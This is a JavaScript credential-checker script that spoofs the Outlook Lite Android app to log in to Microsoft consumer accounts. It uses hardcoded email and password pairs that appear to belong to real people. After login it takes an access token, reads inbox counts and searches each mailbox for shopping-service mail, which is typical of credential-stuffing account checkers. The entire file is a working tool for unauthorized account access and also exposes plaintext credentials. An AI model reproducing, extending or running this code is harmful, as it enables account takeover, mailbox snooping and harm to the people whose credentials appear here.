import axios from 'axios';
import { v4 as uuidv4 } from 'uuid';

import { wrapper } from 'axios-cookiejar-support';
import { CookieJar } from 'tough-cookie';
import { exit } from 'node:process';

const jar = new CookieJar(); // a jar that will store all cookies received from the server
const client = wrapper(axios.create({ jar }));

// Step 1: Generate a GUID
const COID = uuidv4();
// const USER = 'BradleyMark9862@outlook.com';
// const PASS = 'dkedkn7102';
const USER = 'ferni_94000@hotmail.com';
const PASS = 'congrio94';

const idpRes = await client.get(`https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress=${USER}`, {
  headers: {
    'X-OneAuth-AppName': 'Outlook Lite',
    'X-Office-Version': '3.11.0-minApi24',
    'X-CorrelationId': COID,
    'X-Office-Application': '145',
    'X-OneAuth-Version': '1.83.0',
    'X-Office-Platform': 'Android',
    'X-Office-Platform-Version': '28',
    'Enlightened-Hrd-Client': '0',
    'X-OneAuth-AppId': 'com.microsoft.outlooklite',
    'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)',
    'Host': 'odc.officeapps.live.com',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'gzip'
  }
});

const responseBody = idpRes.data;

if (responseBody.includes("MSAccount")) {
    // Proceed with Microsoft Account auth

    const authUrl = `https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint=${USER}&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D`;

    const oauthRes = await client.get(authUrl, {
        headers: {
            'Host': 'login.microsoftonline.com',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
            'return-client-request-id': 'false',
            'client-request-id': '205740b4-7709-4500-a45b-b8e12f66c738',
            'x-ms-sso-ignore-sso': '1',
            'correlation-id': COID,
            'x-client-ver': '1.1.0+9e54a0d1',
            'x-client-os': '28',
            'x-client-sku': 'MSAL.xplat.android',
            'x-client-src-sku': 'MSAL.xplat.android',
            'X-Requested-With': 'com.microsoft.outlooklite',
            'Sec-Fetch-Site': 'none',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-User': '?1',
            'Sec-Fetch-Dest': 'document',
            'Accept-Encoding': 'gzip, deflate',
            'Accept-Language': 'en-US,en;q=0.9'
        }
    });

    const postUrlMatch = oauthRes.data.match(/urlPost:'([^']+)'/);
    const URL = postUrlMatch ? postUrlMatch[1] : null;

    const ppftMatch = oauthRes.data.match(/name="PPFT" id="i0327" value="([^"]+)"/);
    const PPFT = ppftMatch ? ppftMatch[1] : null;

    const AD = authUrl.split('haschrome=1')[0]; // or with regex if more strict

    const LOGIN = `i13=1&login=${USER}&loginfmt=${USER}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd=${PASS}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT=${PPFT}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960`;

    const CONTENT_LENGTH = Buffer.byteLength(LOGIN, 'utf-8');

    const liveCookies = jar.getCookiesSync('https://login.live.com');
    const officeCookies = jar.getCookiesSync('https://login.microsoftonline.com');
    const allCookies = [...liveCookies, ...officeCookies];
    const getCookieValue = (name) => {
        const cookie = allCookies.find(c => c.key === name);
        return cookie ? cookie.value : '';
    };
    
    const loginPostRes = await client.post(URL, LOGIN, {
        headers: {
            'Host': 'login.live.com',
            'Connection': 'keep-alive',
            'Content-Length': CONTENT_LENGTH.toString(),
            'Cache-Control': 'max-age=0',
            'Upgrade-Insecure-Requests': '1',
            'Origin': 'https://login.live.com',
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
            'X-Requested-With': 'com.microsoft.outlooklite',
            'Sec-Fetch-Site': 'same-origin',
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-User': '?1',
            'Sec-Fetch-Dest': 'document',
            'Referer': `${AD}haschrome=1`,
            'Accept-Encoding': 'gzip, deflate',
            'Accept-Language': 'en-US,en;q=0.9',
            'Cookie': `MSPRequ=${getCookieValue('MSPRequ')}; uaid=${getCookieValue('uaid')}; RefreshTokenSso=${getCookieValue('RefreshTokenSso')}; MSPOK=${getCookieValue('MSPOK')}; OParams=${getCookieValue('OParams')}; MicrosoftApplicationsTelemetryDeviceId=${COID}`
        },
        maxRedirects: 0,
        validateStatus: status => status < 400 || status === 302
    });

    // Check for specific indicators
    const body = loginPostRes.data;
    console.log('Contains error message:', body.includes("Your account or password is incorrect"));
    console.log('Contains 2FA prompt:', body.includes("verify") || body.includes("code"));
    console.log('Contains success redirect:', body.includes("window.location") || body.includes("redirect"));
    console.log('Still has login form:', body.includes("PPFT"));
    

    console.log('Status:', loginPostRes.status);
    console.log('Status Text:', loginPostRes.statusText);
    console.log('Headers:', loginPostRes.headers?.location);

    const cookies = loginPostRes.headers['set-cookie'] || [];
    const location = loginPostRes.headers.location || '';
    const codeMatch = location.match(/code=([^&]+)/);
    const Code = codeMatch ? codeMatch[1] : null;

    console.log(`Code : ${Code}`);

    const mspcidCookie = cookies.find(c => c.startsWith('MSPCID='));
    const MSPCID = mspcidCookie ? mspcidCookie.split(';')[0].split('=')[1] : null;

    const CID = MSPCID ? MSPCID.toUpperCase() : null;

    const tokenRes = await client.post('https://login.microsoftonline.com/consumers/oauth2/v2.0/token',
    new URLSearchParams({
        client_info: '1',
        client_id: 'e9b154d0-7658-433b-bb25-6b8e0a8a7c59',
        redirect_uri: 'msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D',
        grant_type: 'authorization_code',
        code: Code,
        scope: 'profile,openid,offline_access,https://outlook.office.com/M365.Access'
    }).toString(),
    {
        headers: {
        'Content-Type': 'application/x-www-form-urlencoded'
        },
        maxRedirects: 0,
        validateStatus: status => status < 400 || status === 302
    });

    if (!tokenRes.data || !tokenRes.data.access_token) {
        throw new Error('Token exchange failed: no access_token found');
    }
    
    const ATK = tokenRes.data.access_token; // ✅ Save the token

    console.log(`ATK : ${ATK}`);  

    const startupDataRes = await client.post(
        `https://outlook.live.com/owa/${encodeURIComponent(USER)}/startupdata.ashx?app=Mini&n=0`,
        '',
        {
            headers: {
                'Content-Type': 'application/json',
                'Host': 'outlook.live.com',
                'content-length': '0',
                'x-owa-sessionid': COID,
                'x-req-source': 'Mini',
                'authorization': `Bearer ${ATK}`,
                'user-agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36',
                'action': 'StartupData',
                'x-owa-correlationid': COID,
                'ms-cv': 'YizxQK73vePSyVZZXVeNr+.3',
                'content-type': 'application/json; charset=utf-8',
                'accept': '*/*',
                'origin': 'https://outlook.live.com',
                'x-requested-with': 'com.microsoft.outlooklite',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-mode': 'cors',
                'sec-fetch-dest': 'empty',
                'referer': 'https://outlook.live.com/',
                'accept-encoding': 'gzip, deflate',
                'accept-language': 'en-US,en;q=0.9'
            }
        }
    );

    const data = JSON.stringify(startupDataRes.data);

    const totalInboxMatch = data.match(/DisplayName":"Inbox","TotalCount":(\d+)/);
    const unreadMatch = data.match(/"UnreadCount":(\d+)/);
    const subjectMatch = data.match(/"ConversationTopic":"(.*?)",/);

    const totalInbox = totalInboxMatch ? parseInt(totalInboxMatch[1], 10) : null;
    const totalUnread = unreadMatch ? parseInt(unreadMatch[1], 10) : null;
    const inboxSubject = subjectMatch ? subjectMatch[1] : null;

    console.log('Total Inbox Message:', totalInbox);
    console.log('Total Unread Message:', totalUnread);
    console.log('Inbox Subject:', inboxSubject);

    // === KeyCheck ===
    if (totalInbox !== null && totalInbox < 1) {
      console.log('KeyCheck triggered: Total inbox is less than 1');
    }

      //console.log('LastSender full object:', startupDataRes.data.findMailFolderItem.Body.ResponseMessages.Items[0].RootFolder.Items[0].From);

    // const conversations = startupDataRes.data.findMailFolderItem.Body.ResponseMessages.Items[0].RootFolder.Items;

    // const macthedConversations = [];

    // for (const conversation of conversations) {
    //     console.log(`From: ${conversation.From?.Mailbox?.EmailAddress}`);
    // }

    //console.log(`Found ${macthedConversations.length} conversations`);

    const K = "noreply@shop.app";

    try {
        const body = `{
            "Cvid": "7ef2720e-6e59-ee2b-a217-3a4f427ab0f7",
            "Scenario": { "Name": "owa.react" },
            "TimeZone": "Egypt Standard Time",
            "TextDecorations": "Off",
            "EntityRequests": [{
              "EntityType": "Conversation",
              "ContentSources": ["Exchange"],
              "Filter": {
                "Or": [
                  { "Term": { "DistinguishedFolderName": "msgfolderroot" } },
                  { "Term": { "DistinguishedFolderName": "DeletedItems" } }
                ]
              },
              "From": 0,
              "Query": { "QueryString": "${K}" },
              "RefiningQueries": null,
              "Size": 25,
              "Sort": [
                { "Field": "Score", "SortDirection": "Desc", "Count": 3 },
                { "Field": "Time", "SortDirection": "Desc" }
              ],
              "EnableTopResults": true,
              "TopResultsCount": 3
            }],
            "AnswerEntityRequests": [{
              "Query": { "QueryString": "${K}" },
              "EntityTypes": ["Event", "File"],
              "From": 0,
              "Size": 10,
              "EnableAsyncResolution": true
            }],
            "QueryAlterationOptions": {
              "EnableSuggestion": true,
              "EnableAlteration": true,
              "SupportedRecourseDisplayTypes": [
                "Suggestion",
                "NoResultModification",
                "NoResultFolderRefinerModification",
                "NoRequeryModification",
                "Modification"
              ]
            },
            "LogicalId": "446c567a-02d9-b739-b9ca-616e0d45905c"
          }`;
    
        const searchResponse = await client.post(
          'https://outlook.live.com/search/api/v2/query?n=124&cv=tNZ1DVP5NhDwG%2FDUCelaIu.124',
          body,
          {
            headers: {
              'User-Agent': 'Outlook-Android/2.0',
              'Pragma': 'no-cache',
              'Accept': 'application/json',
              'ForceSync': 'false',
              'Authorization': `Bearer ${ATK}`,
              'X-AnchorMailbox': `CID:${CID}`,
              'Host': 'substrate.office.com',
              'Connection': 'Keep-Alive',
              'Accept-Encoding': 'gzip',
              'Content-Type': 'application/json'
            }
          }
        );
    
        console.log('Search result:', searchResponse.data.EntitySets[0].ResultSets);
    
      } catch (error) {
        console.error('Search request failed:', error.message);
      }

} else if (
    responseBody.includes("Neither") ||
    responseBody.includes("Both") ||
    responseBody.includes("Placeholder") ||
    responseBody.includes("OrgId")
) {
    // Unsupported or enterprise account path; considered a failure
    throw new Error("Unsupported account type");
}


